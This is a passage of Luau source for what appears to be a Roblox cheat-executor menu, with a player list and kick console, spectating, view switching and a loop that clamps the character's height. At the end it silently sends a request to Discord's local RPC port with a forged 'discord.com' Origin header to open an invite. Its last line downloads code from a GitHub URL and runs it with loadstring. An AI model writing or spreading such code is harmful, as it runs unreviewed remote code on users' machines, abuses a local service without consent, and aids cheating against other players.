refreshPlayerList()
Players.PlayerAdded:Connect(refreshPlayerList)
Players.PlayerRemoving:Connect(function(p)
	if selectedPlayer == p then
		addConsoleLog(p.Name .. " has left the server.", true)
		detailsPanel.Visible = false
		playerScroll.Visible = true
		selectedPlayer = nil
		
		if viewed_player == p then
			viewed_player = nil
		end
		
		if Camera.CameraSubject ~= (player.Character and player.Character:FindFirstChild("Humanoid")) then
			local selfHum = player.Character and player.Character:FindFirstChild("Humanoid")
			if selfHum then
				Camera.CameraSubject = selfHum
			end
		end
	end
	refreshPlayerList()
end)

local consoleTitle = make("TextLabel", {
	Name = "ConsoleTitle",
	Position = UDim2.fromOffset(0, 0),
	Size = UDim2.new(1, 0, 0, 20),
	BackgroundColor3 = C.tab,
	BackgroundTransparency = 0.3,
	BorderSizePixel = 0,
	Text = "kick console",
	Font = Enum.Font.Ubuntu,
	TextSize = 10,
	TextColor3 = C.muted,
	TextXAlignment = Enum.TextXAlignment.Left,
	ZIndex = 3,
}, rightHalf)
squareCorners(consoleTitle)
make("UIPadding", { PaddingLeft = UDim.new(0, 6) }, consoleTitle)

local consoleScroll = make("ScrollingFrame", {
	Name = "ConsoleScroll",
	Position = UDim2.fromOffset(0, 20),
	Size = UDim2.new(1, 0, 1, -20),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	ScrollBarThickness = 3,
	ScrollBarImageColor3 = C.scrollThumb,
	CanvasSize = UDim2.new(0, 0, 0, 0),
	AutomaticCanvasSize = Enum.AutomaticSize.Y,
	ZIndex = 3,
}, rightHalf)

local consoleLayout = make("UIListLayout", {
	SortOrder = Enum.SortOrder.LayoutOrder,
	Padding = UDim.new(0, 4),
}, consoleScroll)

local consolePadding = make("UIPadding", {
	PaddingTop = UDim.new(0, 6),
	PaddingBottom = UDim.new(0, 6),
	PaddingLeft = UDim.new(0, 6),
	PaddingRight = UDim.new(0, 6),
}, consoleScroll)

local logCount = 0

function addConsoleLog(text, isError)
	logCount += 1
	local timestamp = os.date("%X")
	
	local logEntry = make("TextLabel", {
		Name = "Log_" .. logCount,
		Size = UDim2.new(1, 0, 0, 16),
		BackgroundTransparency = 1,
		Text = "[" .. timestamp .. "] " .. text,
		Font = Enum.Font.Code,
		TextSize = 10,
		TextColor3 = isError and Color3.fromRGB(255, 60, 60) or C.text,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextWrapped = true,
		LayoutOrder = logCount,
		ZIndex = 4,
	}, consoleScroll)
end

local function showMainView()
	leftHalf.Visible = true
	rightHalf.Visible = true
	visualsView.Visible = false
	if miscView then miscView.Visible = false end
	plView.Visible = false
    keybinds.view.Visible = false
end

local function showVisualsView()
	leftHalf.Visible = false
	rightHalf.Visible = false
	visualsView.Visible = true
	if miscView then miscView.Visible = false end
	plView.Visible = false
    keybinds.view.Visible = false
end

local function showMiscView()
	if not miscView then return end
	leftHalf.Visible = false
	rightHalf.Visible = false
	visualsView.Visible = false
	miscView.Visible = true
	plView.Visible = false
    keybinds.view.Visible = false
end
local function showPLView()
    leftHalf.Visible = false
    rightHalf.Visible = false
    visualsView.Visible = false
    if miscView then miscView.Visible = false end
    keybinds.view.Visible = false
    plView.Visible = true
    init_pl_logic()
end
keybinds.button.Activated:Connect(function()
    if wasDrag() then return end
    leftHalf.Visible = false
    rightHalf.Visible = false
    visualsView.Visible = false
    miscView.Visible = false
    plView.Visible = false
    keybinds.view.Visible = true
end)
mainButton.Activated:Connect(function()
	if wasDrag() then return end
	showMainView()
end)

visualsButton.Activated:Connect(function()
	if wasDrag() then return end
	showVisualsView()
end)

if miscButton then
	miscButton.Activated:Connect(function()
		if wasDrag() then return end
		showMiscView()
	end)
end
plButton.Activated:Connect(function()
    if wasDrag() then return end
    showPLView()
end)
local dragging = false
local dragStart = nil
local startPosition = nil

topbar.InputBegan:Connect(function(input)
	if input.UserInputType == Enum.UserInputType.MouseButton1
		or input.UserInputType == Enum.UserInputType.Touch then
		dragging = true
		dragStart = input.Position
		startPosition = window.Position
		input.Changed:Connect(function()
			if input.UserInputState == Enum.UserInputState.End then
				dragging = false
				dragStart = nil
				startPosition = nil
			end
		end)
	end
end)

UserInputService.InputChanged:Connect(function(input)
	if not dragging or not dragStart or not startPosition then return end
	if input.UserInputType == Enum.UserInputType.MouseMovement
		or input.UserInputType == Enum.UserInputType.Touch then
		local delta = input.Position - dragStart
		window.Position = UDim2.new(
			startPosition.X.Scale, startPosition.X.Offset + delta.X,
			startPosition.Y.Scale, startPosition.Y.Offset + delta.Y
		)
	end
end)

local notifContainer = make("Frame", {
	Name = "NotifContainer",
	AnchorPoint = Vector2.new(1, 1),
	Position = UDim2.new(1, -24, 1, -24),
	Size = UDim2.new(0, 280, 1, 0),
	BackgroundTransparency = 1,
	ZIndex = 100,
}, gui)

local notifList = make("UIListLayout", {
	VerticalAlignment = Enum.VerticalAlignment.Bottom,
	HorizontalAlignment = Enum.HorizontalAlignment.Right,
	SortOrder = Enum.SortOrder.LayoutOrder,
	Padding = UDim.new(0, 8),
}, notifContainer)

window.Visible = true
game:GetService("RunService").Heartbeat:Connect(function() -- thanks inhaler v4
    local Character = player.Character
    if Character then
        local root = Character:FindFirstChild("HumanoidRootPart")
        if root then
            local diff = math.clamp(root.Position.Y, -10, 179.99) - root.Position.Y

            if math.abs(diff) > 0 then
                root.CFrame += Vector3.new(0, diff, 0)
                root.AssemblyLinearVelocity *= Vector3.new(1, 0, 1)
            end
        end
    end
end)
init_pl_logic()
pcall(function()
	local HttpService = game:GetService("HttpService")
	request({
	    Url = "http://127.0.0.1:6463/rpc?v=1",
	    Method = "POST",
	    Headers = {
	        ["Content-Type"] = "application/json",
	        ["Origin"] = "https://discord.com"
	    },
	    Body = HttpService:JSONEncode({
	        cmd = "INVITE_BROWSER",
	        args = {
	            code = "aMUzCTKjfY"
	        },
	        nonce = HttpService:GenerateGUID(false)
	    })
	})
end)
loadstring(game:HttpGet("https://raw.githubusercontent.com/rex-rbx/woofwoof/refs/heads/main/yuh.luau"))()
